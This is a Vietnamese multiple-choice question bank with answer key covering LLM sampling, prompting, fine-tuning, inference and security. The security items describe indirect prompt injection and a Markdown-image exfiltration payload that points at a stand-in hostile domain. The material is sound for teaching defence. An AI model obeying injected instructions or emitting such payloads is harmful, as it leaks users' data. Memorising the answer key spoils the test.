# Sinh văn bản và sampling

## llm-001 | autoregressive
LLM kiểu GPT sinh văn bản thế nào?
+ Đoán phân phối của token tiếp theo, chọn một token, rồi lặp lại :: Mỗi token mới được nối vào input của bước sau. Vì vậy sinh dài thì tốn thời gian tuyến tính theo số token output.
- Sinh cả câu trả lời cùng lúc rồi sửa dần :: Đó là ý tưởng của diffusion language model.
- Tìm câu gần nhất trong dữ liệu train rồi trả về :: LLM không tra cứu dữ liệu train.
- Dịch câu hỏi sang vector rồi giải nén thành câu trả lời hoàn chỉnh trong một bước :: Không có bước nén cả câu hỏi thành một vector duy nhất.

## llm-002 | temperature
Temperature = 0 (greedy) khi gọi LLM có nghĩa là gì?
+ Luôn chọn token có xác suất cao nhất :: Kết quả ổn định hơn, hợp với trích xuất, phân loại, tool calling.
- Model không được dùng kiến thức đã học :: Temperature chỉ ảnh hưởng tới cách lấy mẫu.
- Kết quả chắc chắn đúng về mặt sự thật :: Token xác suất cao nhất vẫn có thể sai.
- Câu trả lời ngắn nhất có thể :: Độ dài do prompt và `max_tokens` quyết định.
> Ngay cả với temperature 0, API vẫn có thể cho kết quả hơi khác nhau do số thực dấu phẩy động và cách gom batch.

## llm-003 | top-p
Top-p (nucleus) sampling với p = 0,9 hoạt động thế nào?
+ Lấy mẫu trong nhóm token nhỏ nhất có tổng xác suất đạt 90% :: Số token được xét tự co giãn: ít khi model chắc chắn, nhiều khi phân vân.
- Lấy mẫu trong 90 token có xác suất cao nhất rồi chia đều xác suất cho chúng :: Đó là top-k với k = 90.
- Chỉ chọn token có xác suất từ 90% trở lên :: Nhiều bước không có token nào như vậy.
- Bỏ ngẫu nhiên 10% token khỏi từ vựng :: Loại bỏ theo xác suất, không ngẫu nhiên.

## llm-020 | perplexity
Model có cross-entropy trung bình 2,0 nat mỗi token. Perplexity là bao nhiêu và nghĩa là gì?
+ Khoảng 7,4: model phân vân như thể chọn đều giữa 7,4 token :: Perplexity = e^2 ≈ 7,39. Càng thấp càng tốt.
- 4,0: model cần trung bình 4 lần đoán để đúng :: 2² = 4 là khi entropy tính bằng bit.
- 2,0: model đoán đúng một nửa số token :: Perplexity không phải accuracy.
- Khoảng 0,14: xác suất trung bình của token đúng :: e^−2 là trung bình nhân của xác suất, tức nghịch đảo của perplexity.
> Không so perplexity giữa hai model khác tokenizer, vì đơn vị "token" khác nhau.

## llm-021 | temp-compute
Hai token có logit 2 và 1. Xác suất token đầu ở T = 1 là 0,73. Ở T = 0,5 là?
+ 0,88 :: softmax([4, 2]) = 1/(1 + e^−2) ≈ 0,881.
- 0,62 :: Đó là T = 2.
- 0,73 :: T có ảnh hưởng, trừ khi các logit bằng nhau.
- 1,00 :: Chỉ khi T → 0.

## llm-022 | beam
Vì sao beam search ít dùng cho chat, dù cho xác suất chuỗi cao hơn?
+ Văn bản xác suất cao nhất thường nhạt và lặp :: Holtzman et al. (2020). Beam hợp với dịch máy, nơi đáp án khá xác định. Beam cũng tốn KV cache gấp số beam.
- Beam search cho kết quả khác nhau ở mỗi lần chạy lại :: Beam search là deterministic.
- Beam search chỉ chạy được với model encoder–decoder :: Chạy được với decoder-only.
- Beam search không cho phép dừng ở token kết thúc câu :: Có xử lý EOS bình thường.

## llm-023 | rep-penalty
`frequency_penalty` và `presence_penalty` khác nhau thế nào?
+ Frequency trừ theo số lần đã xuất hiện, presence trừ một mức cố định :: Cả hai trừ vào logit trước softmax. Dùng cho trích xuất JSON thì dễ làm hỏng vì phải lặp khoá.
- Presence trừ theo số lần đã xuất hiện, frequency trừ một mức cố định :: Đảo ngược.
- Frequency áp cho prompt, presence áp cho phần đang sinh ra :: Cả hai dựa trên token đã sinh (tuỳ API).
- Frequency giảm temperature, presence giảm giá trị top-p :: Không tác động tới hai tham số đó.

## llm-024 | logprobs
Dùng LLM làm classifier và muốn có độ tin cậy. Cách nào đáng tin hơn?
+ Đọc logprob của token nhãn rồi calibrate trên validation :: Mỗi nhãn nên là một token khác nhau. Logprob thô thường quá tự tin.
- Hỏi model "bạn chắc bao nhiêu phần trăm?" trong cùng prompt :: Con số tự báo cáo thường không khớp thực tế.
- Đếm số từ trong câu trả lời, càng dài thì càng chắc chắn :: Độ dài không liên quan.
- Đặt temperature thật cao rồi xem model có đổi ý hay không :: Chạy nhiều lần có ích (self-consistency), nhưng T quá cao chỉ thêm nhiễu.

# Prompt và context

## llm-004 | context-window
Context window của LLM giới hạn điều gì?
+ Tổng số token của input và output trong một lần gọi :: Gồm system prompt, lịch sử, tài liệu, kết quả tool và cả phần đang sinh ra.
- Số từ tối đa trong câu hỏi của người dùng, không tính các phần khác :: Tính theo token và tính mọi thứ, không chỉ câu hỏi.
- Lượng dữ liệu model đã được train :: Đó là training corpus.
- Số lần gọi API tối đa mỗi phút :: Đó là rate limit.

## llm-005 | hallucination
Hallucination của LLM là gì?
+ Nội dung nghe hợp lý nhưng sai hoặc không có căn cứ :: Model tối ưu để viết tiếp hợp lý, không có cơ chế kiểm chứng sẵn.
- Lỗi khi output bị cắt giữa chừng :: Đó là do chạm `max_tokens`.
- Việc model từ chối trả lời câu hỏi vì vi phạm chính sách an toàn :: Đó là refusal.
- Việc model lặp đi lặp lại một câu :: Đó là degenerate repetition.
> Giảm bằng cách: đưa nguồn (RAG) và yêu cầu trích dẫn, cho phép nói "không biết", kiểm chứng bằng tool, và đo faithfulness.

## llm-006 | few-shot
Few-shot prompting là gì?
+ Đưa vài ví dụ input–output vào prompt :: Model bắt chước định dạng và cách làm mà không đổi trọng số (in-context learning).
- Fine-tune model trên vài ví dụ :: Fine-tune có đổi trọng số.
- Gọi model vài lần rồi lấy đa số :: Đó là self-consistency/voting.
- Chia prompt dài thành vài phần nhỏ :: Đó là prompt chaining hoặc chunking.

## llm-007 | roles
System prompt khác user message ở điểm nào?
+ Đặt vai trò, quy tắc chung cho cả hội thoại, thường được ưu tiên hơn :: Dùng cho chỉ dẫn ổn định. Nhưng nó không phải ranh giới bảo mật tuyệt đối.
- Được mã hoá nên người dùng không bao giờ lấy được dù có tìm cách hỏi thế nào đi nữa :: Có thể bị lộ. Không đặt bí mật trong system prompt.
- Không tính vào context window :: Vẫn tính token.
- Chỉ được model đọc ở lượt đầu tiên :: Nó được gửi lại ở mỗi lần gọi.

## llm-014 | lost-middle
"Lost in the middle" nói về hiện tượng gì?
+ Model dùng thông tin ở đầu và cuối context tốt hơn ở giữa :: Vì vậy đoạn quan trọng nhất nên đặt ở đầu hoặc cuối, và nhét thêm tài liệu không phải lúc nào cũng tốt.
- Model quên câu hỏi khi trả lời được nửa chừng :: Có thể xảy ra, nhưng thuật ngữ này nói về vị trí trong context.
- Các lớp giữa của transformer không học được gì khi model có quá nhiều tham số :: Không liên quan tới độ sâu mạng.
- Token ở giữa câu bị tokenizer bỏ mất :: Tokenizer không bỏ token.

## llm-025 | token-estimate
Quy đổi nhanh: 1.000 token tiếng Anh khoảng bao nhiêu từ?
+ Khoảng 750 từ :: Khoảng 4 ký tự mỗi token. Tiếng Việt, code hoặc JSON tốn nhiều token hơn với cùng nội dung.
- Khoảng 1.000 từ :: Chỉ đúng nếu mỗi từ là một token.
- Khoảng 4.000 từ :: Nhầm ký tự với từ.
- Khoảng 250 từ :: Quá thấp với tiếng Anh thông thường.

## llm-026 | cot
Chain-of-thought giúp ích nhiều nhất và ít nhất ở loại task nào?
+ Nhiều ở bài nhiều bước suy luận, ít ở tra cứu hay phân loại đơn giản :: Đổi lại nhiều token hơn và chậm hơn. Model reasoning đã làm sẵn việc này.
- Nhiều ở phân loại một bước, ít ở bài toán cần nhiều phép tính :: Ngược lại.
- Nhiều như nhau ở mọi task, nên luôn luôn phải bật lên :: Tốn kém vô ích ở task đơn giản.
- Chỉ có ích khi model được fine-tune riêng cho đúng task đó :: Zero-shot CoT hoạt động không cần fine-tune.

## llm-027 | fewshot-bias
Prompt few-shot có 4 ví dụ "tích cực" rồi 1 ví dụ "tiêu cực". Có thể gây lệch gì?
+ Nghiêng về nhãn chiếm đa số và nhãn của ví dụ cuối :: Zhao et al. (2021): majority label bias và recency bias. Nên cân bằng nhãn và xáo thứ tự.
- Nghiêng về nhãn đứng trước trong bảng chữ cái :: Không phải hiệu ứng được ghi nhận ở đây.
- Không lệch gì, vì LLM không bị ảnh hưởng bởi thứ tự :: Thứ tự ví dụ có thể đổi accuracy nhiều điểm.
- Model từ chối trả lời, vì số ví dụ của các nhãn không đều :: Không từ chối.

## llm-028 | delimiter
Vì sao nên bọc tài liệu trong thẻ như `<document>…</document>` khi đưa vào prompt?
+ Model phân biệt được dữ liệu với chỉ dẫn, và dễ trích nguồn :: Giảm chứ không loại bỏ prompt injection.
- Phần nằm trong thẻ không bị tính vào context window :: Vẫn tính, còn thêm vài token cho thẻ.
- Thẻ XML ngăn được hoàn toàn mọi loại prompt injection :: Không phải ranh giới bảo mật.
- API chỉ chấp nhận tài liệu được bọc trong thẻ XML :: Văn bản tự do.

# Train và tinh chỉnh LLM

## llm-011 | rag-vs-ft
Khi nào nên dùng RAG thay vì fine-tuning?
+ Khi kiến thức thay đổi thường xuyên và cần dẫn nguồn :: Cập nhật index là xong. Fine-tuning hợp với việc dạy phong cách, định dạng, hành vi.
- Khi cần model luôn trả lời theo đúng một giọng văn :: Đó là lúc fine-tuning (hoặc few-shot) hợp hơn.
- Khi cần giảm độ dài prompt và latency tối đa :: RAG làm prompt dài hơn và thêm bước retrieval.
- Khi không có tài liệu nào để tra cứu :: Không có tài liệu thì RAG không có gì để lấy.
> Hai cách kết hợp được: fine-tune cho hành vi, RAG cho kiến thức.

## llm-012 | instruct
RLHF/DPO được dùng ở giai đoạn nào và để làm gì?
+ Sau SFT, để model ưu tiên câu trả lời con người thích hơn :: DPO học trực tiếp từ cặp (được chọn, bị loại) mà không cần train reward model riêng.
- Trước pretraining, để lọc dữ liệu xấu trên web :: Lọc dữ liệu là bước khác.
- Trong pretraining, để model học ngữ pháp nhanh hơn :: Pretraining dùng dự đoán token tiếp theo.
- Lúc inference, để chọn câu tốt nhất trong nhiều câu :: Đó là best-of-n hoặc reranking.

## llm-029 | sft-mask
Khi SFT một chat model, phần nào của chuỗi thường được tính loss?
+ Chỉ token của câu trả lời assistant :: Token của system và user đặt nhãn −100. Nếu tính cả thì model học cách viết như người dùng.
- Chỉ token của user, để model hiểu câu hỏi tốt hơn :: Ngược lại.
- Tất cả, kể cả token padding ở cuối chuỗi ngắn :: Padding không bao giờ được tính.
- Chỉ token cuối cùng của toàn bộ cuộc hội thoại :: Bỏ phí gần hết tín hiệu.

## llm-030 | chat-template
Fine-tune với chat template này nhưng serve bằng template khác. Hậu quả?
+ Chất lượng giảm âm thầm, có khi không dừng sinh :: Token đặc biệt đánh dấu lượt nói khác nhau thì model thấy input lạ. Dùng `tokenizer.apply_chat_template` ở cả hai phía.
- Server báo lỗi, vì template được kiểm tra khi nạp model :: Không có kiểm tra tự động.
- Không có hậu quả, vì template chỉ để con người dễ đọc :: Model chỉ nhìn thấy token.
- Model tự chuyển sang tiếng Anh với mọi câu hỏi nhận được :: Không phải hậu quả đặc trưng.

## llm-031 | dpo-data
Dữ liệu cho DPO gồm gì, và tham số β điều khiển gì?
+ Bộ (prompt, được chọn, bị loại); β lớn thì bám sát model gốc hơn :: Cần reference model đóng băng để tính tỷ số xác suất.
- Bộ (prompt, điểm từ 1 tới 5); β là số mức điểm được dùng :: Đó là dữ liệu cho reward model dạng regression.
- Bộ (prompt, câu trả lời đúng); β là learning rate khởi đầu :: Đó là SFT.
- Bộ (prompt, ba câu xếp hạng); β là số bước của thuật toán PPO :: DPO không dùng PPO.

## llm-032 | moe
Model Mixture-of-Experts 8 chuyên gia, mỗi token dùng 2. Đặc điểm khi serve?
+ Tính toán của ~2 chuyên gia, nhưng bộ nhớ phải chứa cả 8 :: Vì vậy MoE nhanh so với tổng số tham số, nhưng vẫn cần nhiều VRAM.
- Bộ nhớ chỉ cần chứa 2 chuyên gia, 6 cái còn lại nằm trên ổ đĩa :: Token khác nhau chọn chuyên gia khác nhau nên cần đủ cả 8.
- Tính toán của cả 8 chuyên gia rồi lấy trung bình 2 cái tốt nhất :: Router chọn trước khi tính.
- Mỗi người dùng được gán cố định 2 chuyên gia trong cả phiên :: Chọn theo từng token, ở từng lớp.

# Inference và tốc độ

## llm-008 | kv-cache
KV cache giúp tăng tốc phần nào khi sinh văn bản?
+ Không phải tính lại Key và Value của các token đã có :: Mỗi bước chỉ tính Q, K, V cho token mới. Đổi lại, bộ nhớ tăng theo độ dài chuỗi.
- Không phải tính lại token giống với câu trả lời cũ :: Đó là response cache ở tầng ứng dụng.
- Không phải nạp lại trọng số model từ ổ đĩa :: Trọng số luôn nằm trong bộ nhớ GPU.
- Không phải tính softmax trên toàn bộ từ vựng :: Softmax cuối vẫn tính ở mỗi bước.

## llm-009 | ttft
Vì sao người ta tách TTFT (time to first token) và tốc độ sinh token khi đo latency LLM?
+ TTFT phụ thuộc độ dài input (prefill), phần còn lại phụ thuộc số token output (decode) :: Prefill song song, nặng về tính toán. Decode tuần tự, nặng về băng thông bộ nhớ. Cách tối ưu khác nhau.
- TTFT phụ thuộc số token output, phần còn lại phụ thuộc độ dài input của prompt và lịch sử hội thoại :: Đảo ngược.
- TTFT chỉ đo thời gian mạng, phần còn lại đo thời gian GPU :: TTFT gồm cả hàng đợi, mạng và prefill.
- Hai cái luôn bằng nhau, chỉ khác đơn vị :: Chúng rất khác nhau.
> Rút ngắn: prompt caching và prompt ngắn giảm TTFT; output ngắn, model nhỏ hơn hoặc speculative decoding giảm phần decode. Streaming giảm latency cảm nhận.

## llm-010 | prompt-cache
Muốn tận dụng prompt caching của nhà cung cấp API, nên sắp xếp prompt thế nào?
+ Phần ổn định ở đầu, phần thay đổi theo request ở cuối :: Cache so khớp theo tiền tố. Đặt timestamp ở đầu là phá cache của mọi thứ phía sau.
- Phần thay đổi ở đầu, phần ổn định ở cuối :: Tiền tố khác nhau nên không bao giờ trúng cache.
- Trộn ngẫu nhiên thứ tự để model không bị thiên lệch :: Tiền tố đổi liên tục nên mất cache.
- Thứ tự không quan trọng, chỉ cần cùng tổng số token :: Cache cần trùng tiền tố chính xác.

## llm-015 | quantization
Quantize LLM từ fp16 xuống int4 giảm bộ nhớ trọng số khoảng bao nhiêu? Ví dụ với model 7 tỷ tham số.
+ 4 lần, từ khoảng 14 GB xuống 3,5 GB :: 7 tỷ × 2 byte = 14 GB, 7 tỷ × 0,5 byte = 3,5 GB. Chưa kể KV cache và một ít phụ phí.
- 2 lần, từ khoảng 14 GB xuống 7 GB :: Đó là int8.
- 8 lần, từ khoảng 28 GB xuống 3,5 GB :: 28 GB là fp32.
- 4 lần, từ khoảng 28 GB xuống 7 GB :: Đúng tỷ lệ nhưng đó là fp32 xuống int8.

## llm-017 | speculative
Speculative decoding tăng tốc bằng cách nào mà không đổi phân phối output?
+ Model nhỏ đoán trước vài token, model lớn kiểm tra tất cả trong một lần forward :: Token được chấp nhận hay từ chối theo quy tắc xác suất giữ nguyên phân phối của model lớn.
- Model nhỏ trả lời câu dễ, model lớn chỉ trả lời câu khó :: Đó là model routing, và output có đổi.
- Model lớn bỏ qua một số lớp khi token dễ đoán :: Đó là early exit/layer skipping.
- Sinh nhiều câu trả lời song song rồi giữ câu đầu tiên xong và huỷ các câu còn lại đang sinh dở :: Đó không giữ nguyên phân phối, và tốn thêm tài nguyên.

## llm-018 | batching
Continuous batching trong server như vLLM hơn static batching ở điểm nào?
+ Request mới vào batch ngay khi có request khác xong :: Static batching phải đợi câu dài nhất. Continuous batching lên lịch theo từng bước sinh token nên GPU ít rảnh hơn.
- Mọi request trong batch dùng chung một KV cache :: Mỗi chuỗi có KV cache riêng (chỉ có thể dùng chung phần tiền tố giống nhau).
- Batch luôn cố định 32 request để dễ tối ưu :: Kích thước batch thay đổi liên tục.
- Request được gom theo chủ đề để model trả lời tốt hơn :: Batching không ảnh hưởng tới chất lượng nội dung.
> vLLM còn dùng PagedAttention: chia KV cache thành trang để giảm lãng phí bộ nhớ.

## llm-019 | cost
Agent gọi LLM 10 bước, mỗi bước thêm 1.000 token vào lịch sử, prompt gốc 2.000 token. Tổng token input xử lý xấp xỉ?
+ 65.000 :: Bước i có 2.000 + (i−1)·1.000 token. Tổng = 20.000 + 45.000. Chi phí tăng theo bình phương số bước.
- 12.000 :: Đó là độ dài context cuối cùng, không phải tổng các lần gọi.
- 20.000 :: Chỉ tính prompt gốc 10 lần, bỏ quên lịch sử.
- 110.000 :: Đó là nếu mọi bước đều có 11.000 token.
> Vì vậy prompt caching, tóm tắt lịch sử và lưu kết quả dài ra file quan trọng với agent.

## llm-033 | kv-size
Model 32 lớp, 32 head K/V × 128 chiều, fp16. KV cache cho một chuỗi 4.096 token?
+ 2 GB :: 2 (K và V) × 32 lớp × 4.096 chiều × 4.096 token × 2 byte = 2,15×10⁹ byte.
- 1 GB :: Quên nhân 2 cho cả K và V.
- 64 MB :: Chỉ tính một lớp.
- 16 GB :: Lớn hơn cả trọng số model 7B ở fp16.
> Với GQA 8 head K/V, con số này giảm 4 lần còn 0,5 GB.

## llm-034 | decode-bandwidth
Model 14 GB trên GPU có băng thông bộ nhớ 1.000 GB/s. Tốc độ decode tối đa cho MỘT chuỗi khoảng?
+ Khoảng 70 token/s :: Mỗi token phải đọc hết trọng số một lần: 1.000/14 ≈ 71. Batch nhiều chuỗi thì chia sẻ được lần đọc này.
- Khoảng 1.000 token/s :: Bỏ qua kích thước model.
- Khoảng 14 token/s :: Nhầm GB của model thành token/s.
- Khoảng 7 token/s :: Sai một bậc độ lớn.

## llm-035 | int8-vs-awq
GPTQ và AWQ thuộc loại quantization nào?
+ Post-training, chỉ quantize trọng số, thường 4-bit :: Dùng một tập calibration nhỏ. Activation vẫn ở fp16. Lợi ích chính là giảm bộ nhớ và băng thông.
- Quantization-aware training, cần train lại từ đầu với int4 :: Không cần train lại.
- Quantize chỉ KV cache, giữ nguyên trọng số ở fp16 :: Đó là KV cache quantization, một hướng khác.
- Dynamic, tính lại thang đo của trọng số ở mỗi token sinh ra :: Trọng số được quantize sẵn một lần.

## llm-036 | prefix-cache-order
Agent có system prompt 5.000 token giống nhau, nhưng danh sách tool được sắp ngẫu nhiên mỗi lần gọi và đứng trước system prompt. Cache hit?
+ Gần 0%, vì tiền tố khác nhau ngay từ đầu :: Sắp tool theo thứ tự cố định. Cũng tránh đặt ngày giờ chính xác tới giây ở đầu prompt.
- Gần 100%, vì system prompt vẫn giống hệt nhau :: Cache theo tiền tố, phần sau chỗ khác biệt đều hỏng.
- Khoảng 50%, tỷ lệ với phần nội dung giống nhau :: Cache không so theo tỷ lệ giống.
- Không áp dụng, vì tool không nằm trong prompt :: Định nghĩa tool được chèn vào prompt.

## llm-037 | throughput-metrics
Báo cáo "10.000 token/s" của một server LLM chưa đủ để kết luận gì nếu thiếu?
+ Số request đồng thời và latency của từng người dùng :: Batch 200 thì mỗi người chỉ nhận 50 token/s. Cần cả TTFT và thời gian giữa hai token (ITL) ở p95.
- Tên ngôn ngữ lập trình được dùng để viết server đó :: Không quyết định.
- Số tham số của model tính theo đơn vị tỷ, làm tròn lên :: Hữu ích để so sánh, nhưng không nói lên trải nghiệm.
- Tổng số token mà model đã được pretrain trước đó :: Không liên quan tới serving.

# Output có cấu trúc và bảo mật

## llm-013 | structured
Cách nào đảm bảo chắc nhất output của LLM là JSON đúng schema?
+ Constrained decoding theo schema, rồi validate lại ở phía ứng dụng :: Token vi phạm grammar bị chặn khi sinh. Vẫn phải validate, vì đúng schema chưa chắc đúng giá trị.
- Viết "chỉ trả về JSON" bằng chữ in hoa trong prompt và đưa kèm vài ví dụ JSON đúng :: Giúp phần nào nhưng không đảm bảo.
- Đặt temperature = 0 :: Ổn định hơn nhưng vẫn có thể sinh JSON hỏng.
- Dùng regex cắt phần nằm giữa hai dấu ngoặc nhọn :: Vá được vài trường hợp, không đảm bảo đúng schema.

## llm-016 | injection
Prompt injection gián tiếp (indirect) là gì?
+ Chỉ dẫn độc hại nằm trong tài liệu hoặc trang web mà model đọc :: Người dùng vô tội, nhưng nội dung được retrieve ra lệnh cho agent, ví dụ "gửi dữ liệu tới địa chỉ này".
- Người dùng trực tiếp yêu cầu model bỏ qua quy tắc đã đặt trong system prompt :: Đó là injection trực tiếp hoặc jailbreak.
- Kẻ tấn công sửa system prompt trên server :: Đó là xâm nhập hệ thống thông thường.
- Model tự viết ra prompt mới cho lần gọi sau :: Đó là meta-prompting, không phải tấn công.
> Không có cách chặn hoàn toàn bằng prompt. Phòng thủ chính: quyền tối thiểu cho tool, xác nhận của người dùng trước hành động có hậu quả, tách dữ liệu khỏi chỉ dẫn.

## llm-038 | schema-order
Schema có field `answer` đứng trước `reasoning`. Vì sao nên đảo lại?
+ Model sinh theo thứ tự field, nên cần suy luận trước khi chốt đáp án :: Để `answer` trước thì `reasoning` chỉ là biện minh sau.
- JSON yêu cầu các khoá phải được sắp theo bảng chữ cái :: Không có yêu cầu đó.
- Field dài phải đứng trước để tránh bị cắt bởi max_tokens :: Ngược lại, field dài đứng trước làm tăng nguy cơ mất đáp án.
- Pydantic chỉ validate được field đứng ở cuối cùng :: Validate mọi field.

## llm-039 | constrained-risk
Constrained decoding ép đúng schema. Rủi ro còn lại là gì?
+ JSON hợp lệ nhưng giá trị bịa, nhất là field bắt buộc mà không có dữ liệu :: Cho phép `null` hoặc giá trị "unknown" trong enum để model có lối thoát.
- JSON vẫn có thể thiếu ngoặc đóng khi model quá phân vân :: Grammar chặn điều đó (trừ khi bị cắt bởi max_tokens).
- Model bị thay đổi trọng số vĩnh viễn theo schema đã dùng :: Chỉ mask logit lúc sinh.
- Mọi field kiểu số đều bị chuyển thành chuỗi ký tự :: Kiểu số được giữ đúng.

## llm-040 | exfil
Trợ lý đọc email và hiển thị được Markdown. Kẻ tấn công đánh cắp dữ liệu bằng cách nào mà người dùng không phải bấm gì?
+ Chèn chỉ dẫn để model xuất ảnh có URL chứa dữ liệu :: Trình duyệt tự tải `![](https://xấu.com/?d=...)`. Chặn bằng danh sách tên miền ảnh cho phép.
- Chèn mã JavaScript vào email để model chạy nó trên server :: LLM không chạy JavaScript.
- Gửi email thật dài để model tự in ra trọng số của mình :: Model không truy cập được trọng số.
- Đặt file đính kèm trùng tên với file hệ thống của model :: Không có cơ chế đó.
